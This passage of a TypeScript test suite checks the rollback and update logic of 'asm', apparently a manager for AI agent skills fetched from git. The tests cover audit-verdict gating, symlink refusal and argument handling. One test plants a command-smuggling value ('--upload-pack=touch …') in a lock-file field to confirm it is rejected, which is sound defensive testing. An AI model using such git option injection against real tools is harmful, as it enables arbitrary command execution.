    await gitIn(work, "commit", "-qm", "v2");
    const v2 = await gitIn(work, "rev-parse", "HEAD");
    const v2Copy = await copyFolder(skill, join(tempDir, "v2-copy"));
    await gitIn(tempDir, "clone", "-q", "--bare", work, bare);

    const skillsDir = join(tempDir, "installed");
    const installedDir = join(skillsDir, "c9");
    const entry: LockEntry = {
      source: `file://${bare}`,
      commitHash: v1,
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
      skillPath,
    };
    return { v1, v2, v1Copy, v2Copy, skillsDir, installedDir, entry };
  }

  type Setup = Awaited<ReturnType<typeof setup>>;

  /** Install `copy` as the skill and lock it at `lockEntry`. */
  async function install(s: Setup, copy: string | null, lockEntry: LockEntry) {
    const { cp } = await import("fs/promises");
    if (!copy) throw new Error("no folder to install");
    await mkdir(s.skillsDir, { recursive: true });
    await cp(copy, s.installedDir, { recursive: true, verbatimSymlinks: true });
    return { entry: lockEntry, writes: 0, audited: [] as string[] };
  }

  function overrides(
    s: Setup,
    lock: Awaited<ReturnType<typeof install>>,
    extra: Partial<_RollbackTestOverrides> = {},
  ): _RollbackTestOverrides {
    return {
      auditFn: async (dir: string) => {
        lock.audited.push(await readFile(join(dir, "body.md"), "utf-8"));
        return { verdict: "safe" };
      },
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: s.skillsDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async (_name: string, e: LockEntry) => {
        lock.writes++;
        lock.entry = e;
      },
      readLockFn: async () => ({ version: 1, skills: { c9: lock.entry } }),
      ...extra,
    };
  }

  beforeEach(async () => {
    tempDir = await realpath(await mkdtemp(join(tmpdir(), "asm-rollback-")));
  });

  afterEach(async () => {
    await rm(tempDir, { recursive: true, force: true });
  });

  test("an update records the previous commit and a rollback restores it byte for byte, then toggles back", async () => {
    const s = await setup();
    const lock = await install(s, s.v1Copy, s.entry);
    const v1Snap = await snapshot(s.installedDir);
    const o = overrides(s, lock);

    const updated = await updateSkill("c9", lock.entry, false, o, s.v2);
    expect(updated.status).toBe("updated");
    expect(lock.entry.commitHash).toBe(s.v2);
    expect(lock.entry.previousCommitHash).toBe(s.v1);
    const v2Snap = await snapshot(s.installedDir);
    expect(v2Snap).toEqual(await snapshot(s.v2Copy!));
    expect(v2Snap).not.toEqual(v1Snap);

    const rolled = await rollbackSkill("C9", false, o);
    expect(rolled).toEqual({
      name: "c9",
      status: "updated",
      oldCommit: shortHash(s.v2),
      newCommit: shortHash(s.v1),
      securityVerdict: "safe",
    });
    expect(await snapshot(s.installedDir)).toEqual(v1Snap);
    expect(v1Snap["alias.md"]).toBe("link:body.md");
    expect(v1Snap["bin.dat"]).toBe(BINARY.toString("base64"));
    expect(v1Snap["new-in-v2.md"]).toBeUndefined();
    expect(lock.entry).toMatchObject({
      commitHash: s.v1,
      previousCommitHash: s.v2,
      source: s.entry.source,
      ref: "main",
      skillPath: "skills/c9",
    });
    // The audit ran on the rolled-back commit's tree, not the installed copy.
    expect(lock.audited).toEqual(["c9 body v2\n", "c9 body v1\n"]);

    expect((await rollbackSkill("c9", false, o)).status).toBe("updated");
    expect(await snapshot(s.installedDir)).toEqual(v2Snap);
    expect(lock.entry.commitHash).toBe(s.v2);
    expect(lock.entry.previousCommitHash).toBe(s.v1);
  });

  test("no recorded previous commit, an unknown name, or a non-OID previous commit fail before any fetch", async () => {
    const s = await setup();
    const lock = await install(s, s.v2Copy, { ...s.entry, commitHash: s.v2 });
    const before = await snapshot(s.installedDir);
    const o = overrides(s, lock);

    expect(await rollbackSkill("c9", true, o)).toEqual({
      name: "c9",
      status: "failed",
      reason:
        'No previous commit recorded: asm records one each time "asm update" replaces the skill, so there is nothing to roll back to',
    });
    expect(await rollbackSkill("nope", true, o)).toEqual({
      name: "nope",
      status: "failed",
      reason: "Not found in the lock file: nothing to roll back",
    });

    const sentinel = join(tempDir, "pwned");
    for (const bad of [
      `--upload-pack=touch ${sentinel}`,
      "abc123",
      "-".repeat(40),
    ]) {
      lock.entry = { ...lock.entry, previousCommitHash: bad };
      expect(await rollbackSkill("c9", true, o)).toEqual({
        name: "c9",
        status: "failed",
        reason:
          "The previous commit recorded in the lock file is not a commit id; nothing was changed",
      });
    }
    lock.entry = { ...lock.entry, previousCommitHash: s.v2.toUpperCase() };
    expect(await rollbackSkill("c9", true, o)).toMatchObject({
      status: "skipped",
      reason: "Already at the previous commit",
    });

    expect(existsSync(sentinel)).toBe(false);
    expect(lock.writes).toBe(0);
    expect(lock.audited).toEqual([]);
    expect(await snapshot(s.installedDir)).toEqual(before);
  });

  test("a warning hold skips the rollback without --yes and applies it with --yes", async () => {
    const s = await setup();
    const lock = await install(s, s.v2Copy, {
      ...s.entry,
      commitHash: s.v2,
      previousCommitHash: s.v1,
    });
    const before = await snapshot(s.installedDir);
    const o = overrides(s, lock, {
      auditFn: async () => ({
        verdict: "warning",
        verdictReason: "Shell commands found",
      }),
    });

    const held = await rollbackSkill("c9", false, o);
    expect(held.status).toBe("skipped");
    expect(held.securityVerdict).toBe("warning");
    expect(held.reason).toContain("Use --yes to roll back anyway.");
    expect(held.reason).not.toContain("update anyway");
    expect(lock.writes).toBe(0);
    expect(await snapshot(s.installedDir)).toEqual(before);

    const forced = await rollbackSkill("c9", true, o);
    expect(forced).toMatchObject({
      status: "updated",
      securityVerdict: "warning",
    });
    expect(await snapshot(s.installedDir)).toEqual(await snapshot(s.v1Copy!));
    expect(lock.entry.commitHash).toBe(s.v1);
  });

  test("a dangerous previous commit is blocked even with --yes", async () => {
    const s = await setup();
    const lock = await install(s, s.v2Copy, {
      ...s.entry,
      commitHash: s.v2,
      previousCommitHash: s.v1,
    });
    const before = await snapshot(s.installedDir);
    const o = overrides(s, lock, {
      auditFn: async () => ({
        verdict: "dangerous",
        verdictReason: "Critical findings",
      }),
    });

    const blocked = await rollbackSkill("c9", true, o);
    expect(blocked.status).toBe("skipped");
    expect(blocked.securityVerdict).toBe("dangerous");
    expect(blocked.reason).toMatch(
      /^Security audit: dangerous — rollback blocked/,
    );
    expect(blocked.reason).not.toContain("install it anyway");
    expect(blocked.reason).toContain(
      `at ${shortHash(s.v1)} and reinstall it by hand to install that commit anyway.`,
    );
    expect(lock.writes).toBe(0);
    expect(await snapshot(s.installedDir)).toEqual(before);
  });

  test("a previous commit whose SKILL.md is gone is refused and the installed copy kept", async () => {
    const s = await setup({
      v1: async (dir) => {
        await writeFile(join(dir, "body.md"), "c9 body v1\n");
      },
      v2: async (dir) => {
        await writeFile(join(dir, "SKILL.md"), skillMd("2.0.0"));
        await writeFile(join(dir, "body.md"), "c9 body v2\n");
      },
    });
    const lock = await install(s, s.v2Copy, {
      ...s.entry,
      commitHash: s.v2,
      previousCommitHash: s.v1,
    });
    const before = await snapshot(s.installedDir);
    const result = await rollbackSkill("c9", true, overrides(s, lock));
    expect(result.status).toBe("failed");
    expect(result.reason).toMatch(
      new RegExp(
        `^SKILL\\.md missing at ${shortHash(s.v1)}: the skill was removed or moved upstream\\. `,
      ),
    );
    expect(lock.writes).toBe(0);
    expect(lock.audited).toEqual([]);
    expect(await snapshot(s.installedDir)).toEqual(before);
  });

  test.skipIf(process.platform === "win32")(
    "a previous commit whose skill folder is a symlink is refused and the installed copy kept",
    async () => {
      const s = await setup({
        v1: async (dir, work) => {
          await rm(dir, { recursive: true });
          await mkdir(join(work, "other", "c9"), { recursive: true });
          await writeFile(
            join(work, "other", "c9", "SKILL.md"),
            skillMd("9.9.9"),
          );
          await writeFile(join(work, "other", "c9", "body.md"), "linked\n");
          await symlink("../other/c9", dir);
        },
        v2: async (dir) => {
          await rm(dir);
          await mkdir(dir);
          await writeFile(join(dir, "SKILL.md"), skillMd("2.0.0"));
          await writeFile(join(dir, "body.md"), "c9 body v2\n");
        },
      });
      expect(s.v1Copy).toBeNull();
      const lock = await install(s, s.v2Copy, {
        ...s.entry,
        commitHash: s.v2,
        previousCommitHash: s.v1,
      });
      const before = await snapshot(s.installedDir);
      const result = await rollbackSkill("c9", true, overrides(s, lock));
      expect(result.status).toBe("failed");
      expect(result.reason).toContain(
        `SKILL.md missing at ${shortHash(s.v1)}: the skill was removed or moved upstream (skills/c9 is a symlink, which asm does not follow).`,
      );
      expect(lock.writes).toBe(0);
      expect(lock.audited).toEqual([]);
      expect(await snapshot(s.installedDir)).toEqual(before);
    },
  );

  test.skipIf(process.platform === "win32")(
    "a dash-led skill path rolls back and never reaches git's argv",
    async () => {
      const s = await setup({ skillPath: "-skills/c9" });
      const lock = await install(s, s.v2Copy, {
        ...s.entry,
        commitHash: s.v2,
        previousCommitHash: s.v1,
      });
      const { execFile } = await import("child_process");
      const { promisify } = await import("util");
      const realGit = (
        await promisify(execFile)("sh", ["-c", "command -v git"])
      ).stdout.trim();
      const shimDir = join(tempDir, "shim");
      const log = join(tempDir, "git-argv.log");
      await mkdir(shimDir);
      await writeFile(
        join(shimDir, "git"),
        `#!/bin/sh\nprintf '%s\\n' "$*" >> "${log}"\nexec "${realGit}" "$@"\n`,
        { mode: 0o755 },
      );
      const savedPath = process.env.PATH;
      process.env.PATH = `${shimDir}:${savedPath}`;
      let result;
      try {
        result = await rollbackSkill("c9", true, overrides(s, lock));
      } finally {
        process.env.PATH = savedPath;
      }
      expect(result.status).toBe("updated");
      expect(await snapshot(s.installedDir)).toEqual(await snapshot(s.v1Copy!));
      expect(lock.entry).toMatchObject({
        commitHash: s.v1,
        previousCommitHash: s.v2,
        skillPath: "-skills/c9",
      });
      const calls = (await readFile(log, "utf8")).trim().split("\n");
      expect(calls.some((c) => / fetch /.test(` ${c} `))).toBe(true);
      for (const call of calls) expect(call).not.toContain("-skills");
    },
  );
});

// Issue #1055: pins the whole result of an update into a folder that is absent.
describe("updateSkill result for an absent target (#1055)", () => {
  let tempDir: string;

  beforeEach(async () => {
    tempDir = await mkdtemp(join(tmpdir(), "asm-update-1055-"));
  });

  afterEach(async () => {
    await rm(tempDir, { recursive: true, force: true });
  });

  test("copies the skill in and reports both commits", async () => {
    const { bareRepoPath, commitHash } = await createBareGitRepo(
      tempDir,
      "absent-skill",
      "# New version\nNew content",
    );
    const skillsDir = join(tempDir, "absent-skills");
    const entry: LockEntry = {
      source: `file://${bareRepoPath}`,
      commitHash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    let writtenCommit: string | undefined;
    const { updateSkill } = await import("./updater");
    const result = await updateSkill("absent-skill", entry, false, {
      auditFn: async () => ({ verdict: "safe" }),
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async (_name: string, lockEntry: LockEntry) => {
        writtenCommit = lockEntry.commitHash;
      },
    });

    expect(result).toEqual({
      name: "absent-skill",
      status: "updated",
      oldCommit: "aaaaaaa",
      newCommit: shortHash(commitHash),
      securityVerdict: "safe",
    });
    expect(writtenCommit).toBe(commitHash);
    expect(
      await readFile(join(skillsDir, "absent-skill", "SKILL.md"), "utf-8"),
    ).toBe("# New version\nNew content");
  });
});
